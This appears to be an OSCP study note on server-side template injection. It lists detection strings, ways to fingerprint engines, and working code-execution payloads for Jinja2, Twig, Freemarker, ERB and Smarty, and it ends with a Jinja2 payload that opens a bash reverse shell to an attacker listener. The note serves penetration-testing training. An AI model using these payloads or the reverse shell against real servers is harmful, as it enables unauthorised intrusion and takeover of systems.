---
title: Server-side template injection (SSTI)
description: Detect template injection, fingerprint the engine, and reach code execution
tags:
  - oscp
  - techniques
  - web
  - ssti
  - rce
  - initial-access
---

# Server-side template injection (SSTI)

## When to use it

User input is rendered back inside a server-side template: a name that reappears on a profile/dashboard, email or document generators, error messages that echo input, search labels, or any "preview" feature. SSTI differs from XSS — the expression is evaluated **on the server**.

## Method

1. Detect: inject a template expression and check whether the server evaluates it.
2. Fingerprint the engine — the RCE payload is engine-specific; the wrong one does nothing.
3. Confirm execution with a benign command before a shell.
4. Convert to a shell with the engine's object/runtime access.
5. Preserve the field, the detection payload, the engine, and the working RCE string.

## Detect

```text
# Polyglot that errors or reflects oddly in most engines
${{<%[%'"}}%\.
# Arithmetic that only a template engine evaluates
{{7*7}}      -> 49  (Jinja2/Twig)
${7*7}       -> 49  (Java/Freemarker/Spring, some others)
#{7*7}       -> 49  (Ruby ERB/slim, some JS)
<%= 7*7 %>   -> 49  (ERB)
{{7*'7'}}    -> 7777777 (Jinja2)  vs  49 (Twig)   <- disambiguates the two
```

If `49` (or `7777777`) comes back, the input is evaluated server-side.

## Fingerprint, then exploit

### Jinja2 / Flask (Python)

```python
# Confirm Python object access
{{ config }}
{{ ''.__class__.__mro__[1].__subclasses__() }}
# RCE (modern, reliable)
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

### Twig (PHP)

```twig
{{ _self.env.registerUndefinedFilterCallback("exec") }}{{ _self.env.getFilter("id") }}
{{ ['id']|filter('system') }}
```

### Freemarker (Java)

```text
<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }
```

### ERB (Ruby)

```erb
<%= `id` %>
<%= system("id") %>
```

### Smarty (PHP)

```smarty
{system('id')}
{php}system('id');{/php}
```

## To a shell

Once a command runs, inject a one-liner from the [[OSCP/Reference/Shells|shells reference]]. Start the listener first.

```python
# Jinja2 example
{{ cycler.__init__.__globals__.os.popen('bash -c "bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1"').read() }}
```

| Signal                                        | Engine / next step                                                         |
|-----------------------------------------------|----------------------------------------------------------------------------|
| `{{7*7}}` -> 49 and `{{7*'7'}}` -> 7777777    | Jinja2 (Python) — use `cycler`/`request` globals                           |
| `{{7*7}}` -> 49 and `{{7*'7'}}` errors/49     | Twig (PHP) — `_self.env` or `filter('system')`                             |
| `${7*7}` -> 49, Java stack traces             | Freemarker/Spring — `Execute` new()                                        |
| `<%= 7*7 %>` -> 49                            | ERB (Ruby) — backticks                                                     |
| Expression reflected literally, not evaluated | Not SSTI — treat as [[OSCP/Reference/Web#Cross-Site Scripting (XSS)|XSS]] |

## HTB examples

- [[Writeups/HTB-Machines/Sightless|Sightless]]: SQLPad template injection (CVE-2022-0944) was the documented execution path — confirm the engine before firing the payload.

## Stop conditions

Fingerprint before you exploit: state the field, the detection result (`49`/`7777777`/error), and the identified engine. If the benign command does not run, recheck the engine rather than guessing payloads. See the [[OSCP/Reference/Web#Server-Side Template Injection (SSTI)|SSTI reference]] for the fuzz string and magic payloads.

Next: stabilize via the [[OSCP/Reference/Shells|shells reference]], then [[OSCP/04-Linux-Escalation/04-Linux-Privilege-Escalation|Linux]] escalation.
